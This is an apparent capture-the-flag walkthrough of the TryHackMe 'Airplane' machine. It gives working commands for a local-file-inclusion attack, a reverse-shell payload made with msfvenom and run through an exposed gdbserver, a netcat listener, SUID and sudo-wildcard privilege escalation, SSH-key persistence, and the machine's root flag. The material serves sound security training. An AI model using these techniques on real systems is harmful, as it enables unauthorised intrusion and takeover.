---
title: "TryHackMe: Airplane"
date: "2026-12-26"
platform: ""
difficulty: "Medium"
category: ""
description: ""
---

Open ports:
22 — SSH
6048 — unidentified (later confirmed to be gdbserver )
8000 — Werkzeug/Python web app
Service/version scan:
nmap -T4 -n -sC -sV -Pn -p- 10.10.47.45

![Screenshot 2026-12-26 180201.png](/Yassir-Dardar-Writeups/assets/images/cd1d4ed7-screenshot-2026-12-26-180201.png)

![The app's "About Airplanes" page, served through the same page parameter — the first hint it's reading local files.](/Yassir-Dardar-Writeups/assets/images/a4f0786a-screenshot-2026-12-26-175542.png)

![Found /airplane , which loads static content through ?page= — a classic Local File Inclusion (LFI) candidate.](/Yassir-Dardar-Writeups/assets/images/d9458677-screenshot-2026-12-26-180017.png)

## LFI Exploitation

Confirmed LFI by reading `/etc/passwd`:

```
http://airplane.thm:8000/airplane?page=../../../../../etc/passwd
```

This revealed two non-system users: `hudson` and `carlos`.

Read `/proc/self/environ` to confirm the web app runs as `hudson`, then pulled the app's source:

```
http://airplane.thm:8000/airplane?page=../../../../../home/hudson/app/app.py
```

```
## Finding gdbserver

Brute-forced `/proc/<pid>/cmdline` through the LFI to enumerate running processes:

```python
import requests

for i in range(1, 1001):
    print(f"\r{i}", end="", flush=True)
    url = f"http://airplane.thm:8000/airplane?page=../../../../../proc/{i}/cmdline"
    response = requests.get(url)

    if response.status_code == 200:
        content = response.text
        if 'Page not found' not in content and content:
            print(f"\r/proc/{i}/cmdline: {content}")
```

This revealed a process running:
```
/usr/bin/gdbserver 0.0.0.0:6048 airplane
```

## ## Foothold as hudson

With a live `gdbserver` listening on port `6048`, generated a reverse-shell ELF payload with `msfvenom`:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<attacker_tun0_ip> LPORT=4444 PrependFork=true -f elf -o binary.elf
```

Started a listener:

```bash
nc -lnvp 4444

Attached to the remote `gdbserver` with GDB and uploaded/executed the payload:

![Attaching GDB to the remote gdbserver on port 6048, uploading binary.elf, and setting it as the remote exec-file.](/Yassir-Dardar-Writeups/assets/images/d0c38b9f-screenshot-2026-12-26-180619.png)

```
```
gdb
target extended-remote airplane.thm:6048
remote put binary.elf /home/hudson/binary.elf
set remote exec-file /home/hudson/binary.elf
run
```

This triggered a connect-back as `hudson` on the `nc` listener. Upgraded to a full TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```
```

## Privilege Escalation: hudson → carlos

```
Enumeration turned up a SUID binary owned by `carlos`:

```bash
find / -perm -4000 -type f 2>/dev/null
```

`/usr/bin/find` had the SUID bit set. Per GTFOBins, abused it directly:

```bash
find . -exec /bin/sh -p \; -quit
id
```

This dropped into a shell with `euid=1000(carlos)`.
```

## Stabilizing access with an SSH key
Generated a fresh keypair on the attacking machine:

![Screenshot 2026-12-26 181141.png](/Yassir-Dardar-Writeups/assets/images/caf16586-screenshot-2026-12-26-181141.png)

```
ssh-keygen -t ed25519 -f id_ed25519 -N ""
cat id_ed25519.pub
```

## From the find -spawned shell (as carlos), wrote the public key into carlos's own authorized_keys :

```
mkdir -p /home/carlos/.ssh
chmod 700 /home/carlos/.ssh
echo '<id_ed25519.pub contents>' > /home/carlos/.ssh/authorized_keys
chmod 600 /home/carlos/.ssh/authorized_keys
```

## Logged in cleanly over SSH:

```
chmod 600 id_ed25519
ssh -i id_ed25519 carlos@airplane.thm
```

## Privilege Escalation: carlos → root

Checked sudo rights:

```
sudo -l
```

Output showed:

```
User carlos may run the following commands on airplane:
(ALL) NOPASSWD: /usr/bin/ruby /root/*.rb
```

The wildcard only restricts the script's name pattern, not its actual location — a classic wildcard/path-traversal sudo
misconfiguration. It can be defeated by writing a script outside /root and reaching it through ../ :

```
echo 'exec "/bin/sh"' > /tmp/shell.rb
sudo /usr/bin/ruby /root/../tmp/shell.rb
id
```

![Screenshot 2026-12-26 181532.png](/Yassir-Dardar-Writeups/assets/images/cf6272dc-screenshot-2026-12-26-181532.png)

## This drops into a root shell. Root flag:

```
190dcbeb688ce5fe029f26a1e5fce002
```

![Screenshot 2026-12-26 181653.png](/Yassir-Dardar-Writeups/assets/images/15478e95-screenshot-2026-12-26-181653.png)

## Thanks for reading through this walkthrough! Have a great day :)
